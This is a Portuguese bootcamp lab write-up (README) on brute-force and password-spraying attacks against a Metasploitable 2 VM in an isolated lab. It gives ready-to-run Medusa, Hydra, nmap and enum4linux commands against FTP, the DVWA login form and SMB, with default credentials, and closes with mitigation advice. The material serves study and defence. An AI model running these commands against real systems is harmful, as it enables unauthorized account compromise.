# 🛡️ Ataques de Força Bruta com Medusa e Kali Linux

Projeto prático do desafio **Santander Bootcamp — Cibersegurança do Zero à Prática (DIO)**.
O objetivo é simular ataques de **força bruta** e **password spraying** contra serviços vulneráveis em um laboratório isolado, usando o **Kali Linux** como máquina atacante e o **Metasploitable 2** como alvo, e então propor **medidas de mitigação**.

> ⚠️ **Aviso legal:** todos os testes foram feitos em um laboratório fechado, em VMs de minha propriedade, sem acesso à internet. Técnicas de força bruta contra sistemas de terceiros sem autorização são crime (no Brasil, Lei 12.737/2012 e Lei 14.155/2021). Use este material **apenas** para estudo em ambiente controlado.

---

## 📑 Índice

- [Ambiente do laboratório](#-ambiente-do-laboratório)
- [Topologia da rede](#-topologia-da-rede)
- [Enumeração inicial (Nmap)](#-enumeração-inicial-nmap)
- [Wordlists](#-wordlists)
- [Cenário 1 — Força bruta em FTP](#-cenário-1--força-bruta-em-ftp-medusa)
- [Cenário 2 — Força bruta em formulário web (DVWA)](#-cenário-2--força-bruta-em-formulário-web-dvwa)
- [Cenário 3 — Password spraying em SMB](#-cenário-3--password-spraying-em-smb--enumeração)
- [Lição aprendida: falso positivo](#-lição-aprendida-o-falso-positivo-do-módulo-http)
- [Medidas de mitigação](#-medidas-de-mitigação)
- [Conclusão](#-conclusão)
- [Referências](#-referências)

---

## 🧪 Ambiente do laboratório

| Componente | Versão / detalhe |
|---|---|
| **Atacante** | Kali Linux (rolling) |
| **Alvo** | Metasploitable 2 |
| **Ferramentas** | Medusa 2.3, Hydra, Nmap, enum4linux |
| **Rede** | Host Only (rede isolada, sem internet) |

> 💡 **Nota sobre a adaptação:** o desafio sugere o VirtualBox, mas meu host é um **Mac com Apple Silicon (M1)**, onde o VirtualBox só executa sistemas ARM. Como o Metasploitable 2 é x86, usei o **UTM** (que emula x86 no M1) para rodar as duas VMs na mesma rede *Host Only*. A técnica é idêntica; só o virtualizador muda. O desafio permite essa adaptação.

---

## 🌐 Topologia da rede

```
        ┌─────────────────────────────────────────────┐
        │              Host (macOS)                    │
        │           Rede Host Only                     │
        │                                              │
        │   ┌──────────────┐      ┌──────────────────┐ │
        │   │  Kali Linux  │      │ Metasploitable 2 │ │
        │   │ 192.168.128.3│─────▶│  192.168.128.2   │ │
        │   │  (atacante)  │      │     (alvo)       │ │
        │   └──────────────┘      └──────────────────┘ │
        └─────────────────────────────────────────────┘
```

Teste de conectividade entre as máquinas:

```bash
ping -c 3 192.168.128.2
```

---

## 🔍 Enumeração inicial (Nmap)

Antes de atacar, é preciso descobrir **quais serviços estão abertos**. Como a rede é isolada (sem DNS), uso `-n` para o Nmap não perder tempo tentando resolver nomes.

```bash
nmap -n -sV -p 21,22,80,139,445 192.168.128.2
```

| Porta | Serviço | Versão | Usado no cenário |
|---|---|---|---|
| 21/tcp | FTP | vsftpd 2.3.4 | Cenário 1 |
| 80/tcp | HTTP | Apache 2.2.8 (DVWA) | Cenário 2 |
| 139/445 tcp | SMB | Samba 3.x | Cenário 3 |

📷 _Evidência:_ `images/01-nmap.png`

---

## 📝 Wordlists

Força bruta depende de boas listas de **usuários** e **senhas**. Criei listas pequenas e direcionadas (incluindo credenciais fracas comuns) para o laboratório.

Criação rápida direto no terminal (o `-e` faz o `\n` virar quebra de linha):

```bash
echo -e "user\nmsfadmin\nservice" > smb_users.txt
echo -e "password\n123456\nWelcome123\nmsfadmin" > senhas_spray.txt
```

Neste repositório as listas completas estão em:

- [`wordlists/usuarios.txt`](wordlists/usuarios.txt)
- [`wordlists/senhas.txt`](wordlists/senhas.txt)

📷 _Evidências:_ `images/02-wordlist-users.png` · `images/02-wordlist-senhas.png`

---

## 🎯 Cenário 1 — Força bruta em FTP (Medusa)

Força bruta clássica: testar **muitos usuários × muitas senhas** contra o serviço FTP.

```bash
medusa -h 192.168.128.2 -U wordlists/usuarios.txt -P wordlists/senhas.txt -M ftp -t 4 -f
```

| Parâmetro | Significado |
|---|---|
| `-h` | host alvo |
| `-U` | arquivo de usuários |
| `-P` | arquivo de senhas |
| `-M ftp` | módulo do serviço FTP |
| `-t 4` | 4 tentativas em paralelo |
| `-f` | para no primeiro acesso válido do host |

➡️ Script pronto: [`scripts/01_ftp_medusa.sh`](scripts/01_ftp_medusa.sh)

**Resultado esperado:** linha `ACCOUNT FOUND: [ftp] ... User: msfadmin Password: msfadmin [SUCCESS]`.

**Validação do acesso** (prova de que a credencial funciona):

```bash
ftp 192.168.128.2
# Usuário: msfadmin / Senha: msfadmin
# -> 230 Login successful.
```

📷 _Evidências:_ `images/03-ftp-medusa.png` (Medusa achando a senha) · `images/03-ftp-acesso.png` (login validado: `230 Login successful` + `ls`)

---

## 🌐 Cenário 2 — Força bruta em formulário web (DVWA)

O DVWA vem embutido no Metasploitable em `http://192.168.128.2/dvwa/` (login real: `admin` / `password`).

Um formulário HTML **não** é autenticação HTTP Basic, então o módulo correto do Medusa é o **`web-form`** (ver a [lição aprendida](#-lição-aprendida-o-falso-positivo-do-módulo-http) abaixo).

**Medusa (módulo web-form):**

```bash
medusa -h 192.168.128.2 -U wordlists/usuarios.txt -P wordlists/senhas.txt -M web-form \
  -m FORM:"/dvwa/login.php" \
  -m FORM-DATA:"post?username=^USER^&password=^PASS^&Login=Login" \
  -m DENY-SIGNAL:"Login failed" -t 4
```

**Alternativa com Hydra** (muito confiável para formulários POST):

```bash
hydra 192.168.128.2 http-form-post \
  "/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:F=Login failed" \
  -l admin -P wordlists/senhas.txt -t 4 -V
```

O `DENY-SIGNAL` / `F=` é o texto que aparece **só quando o login falha**. Para descobri-lo, faça um login errado de propósito no navegador e veja a mensagem.

➡️ Script pronto: [`scripts/03_dvwa_web.sh`](scripts/03_dvwa_web.sh)

**Resultado esperado:** apenas `admin:password` como válido.

📷 _Evidência:_ `images/07-dvwa-web-form.png` e `images/08-dvwa-acesso.png`

---

## 🔐 Cenário 3 — Password spraying em SMB + enumeração

**Password spraying** é o contrário da força bruta: testa **uma senha comum contra muitos usuários**. Isso evita travar contas (bloqueio por tentativas) e é mais discreto.

**Etapa 1 — Enumerar usuários do Samba:**

```bash
enum4linux -U 192.168.128.2
```

**Etapa 2 — Pulverizar uma senha contra todos os usuários:**

```bash
medusa -h 192.168.128.2 -U wordlists/usuarios.txt -p msfadmin -M smbnt -t 2
```

> Repare no `-p` **minúsculo** (uma única senha). O `-P` maiúsculo seria uma lista de senhas.

➡️ Script pronto: [`scripts/02_smb_spray.sh`](scripts/02_smb_spray.sh)

📷 _Evidência:_ `images/04-smb-enum.png` e `images/05-smb-spray.png`

---

## 💡 Lição aprendida: o falso positivo do módulo `http`

Durante os testes, uma primeira tentativa no DVWA usou o módulo errado:

```bash
# ❌ ERRADO — não faça assim
medusa -h 192.168.128.2 -U users.txt -P pass.txt -M http \
  -m PAGE:'/dvwa/login.php' -m FORM:'...' -m 'FAIL=Login failed' -t 6
```

O Medusa respondeu `WARNING: Invalid method: PAGE/FORM/FAIL` e então marcou **TODAS** as combinações usuário:senha como `[SUCCESS]`.

**Por que isso aconteceu:**

1. O módulo `-M http` faz autenticação **HTTP Basic/NTLM** (a janelinha do navegador), e **não** entende formulários HTML.
2. As opções `-m PAGE/FORM/FAIL` não existem nesse módulo — por isso os avisos `Invalid method`.
3. Sem conseguir validar nada, o Medusa apenas requisitou a página. Como `/dvwa/login.php` responde **HTTP 200 para qualquer requisição**, ele interpretou cada tentativa como sucesso.

**Como identificar um falso positivo:** se a ferramenta "encontra" *todas* as senhas, algo está errado. Um login de formulário tem **uma** senha certa, não dez. A correção foi usar o módulo `web-form` (ou o Hydra), que de fato envia o POST e analisa a resposta.

📷 _Evidências:_ `images/06-dvwa-falso-positivo-comando.png` (o comando e os avisos) · `images/06-dvwa-falso-positivo.png` (todas as senhas marcadas como SUCCESS)

> Reconhecer esse falso positivo foi uma das partes mais valiosas do desafio: a ferramenta "funcionou" sem erro de execução, mas o **resultado era inválido**. Saber ler criticamente a saída é tão importante quanto rodar o comando.

---

## 🛠️ Medidas de mitigação

Como **defender** cada serviço contra os ataques acima:

### Contra força bruta (geral)
- **Senhas fortes e únicas** — inviabilizam wordlists comuns.
- **Bloqueio de conta / rate limiting** — travar após N tentativas (ex.: `fail2ban`, `pam_tally2`).
- **MFA (autenticação multifator)** — a senha sozinha deixa de bastar.
- **Monitoramento e alertas** — logar e alertar em picos de falhas de login (SIEM/IDS).

### FTP
- Substituir FTP por **SFTP/FTPS** (o FTP trafega em texto puro).
- Desabilitar login anônimo; restringir por IP.

### Web (DVWA / formulários)
- **Tokens anti-CSRF** e **CAPTCHA** após X falhas.
- Atraso progressivo e bloqueio temporário de IP.
- Nunca revelar se o erro foi no usuário ou na senha.

### SMB
- Desabilitar **SMBv1**; manter o Samba atualizado.
- Política de **bloqueio de conta** para frear o spraying.
- Segmentar a rede e restringir o SMB (portas 139/445) com firewall.

### Boas práticas de infraestrutura
- Desligar serviços não usados (reduz a superfície de ataque).
- Manter tudo atualizado — o Metasploitable é vulnerável justamente por ser antigo.

---

## ✅ Conclusão

Neste projeto configurei um laboratório isolado (Kali + Metasploitable 2) e executei três ataques de força bruta com **Medusa** e ferramentas de apoio:

- **FTP** — força bruta usuário × senha;
- **Web (DVWA)** — força bruta em formulário HTML (com o módulo certo, `web-form`);
- **SMB** — enumeração de usuários + password spraying.

Mais do que rodar comandos, o desafio reforçou a importância de **validar os acessos obtidos**, **reconhecer falsos positivos** e, principalmente, **propor mitigações**. A força bruta só é eficaz contra senhas fracas e serviços mal configurados — exatamente o que as boas práticas de segurança eliminam.

---

## 📚 Referências

- [Kali Linux — Site Oficial](https://www.kali.org/)
- [Medusa — Documentação](http://www.foofus.net/jmk/medusa/medusa.html)
- [DVWA — Damn Vulnerable Web Application](https://github.com/digininja/DVWA)
- [Nmap — Manual Oficial](https://nmap.org/book/)
- [Metasploitable 2 — Documentação (Rapid7)](https://docs.rapid7.com/metasploit/metasploitable-2/)

---

<p align="center">
  Desenvolvido para o <strong>Santander Bootcamp — Cibersegurança do Zero à Prática (DIO)</strong> 🚀
</p>
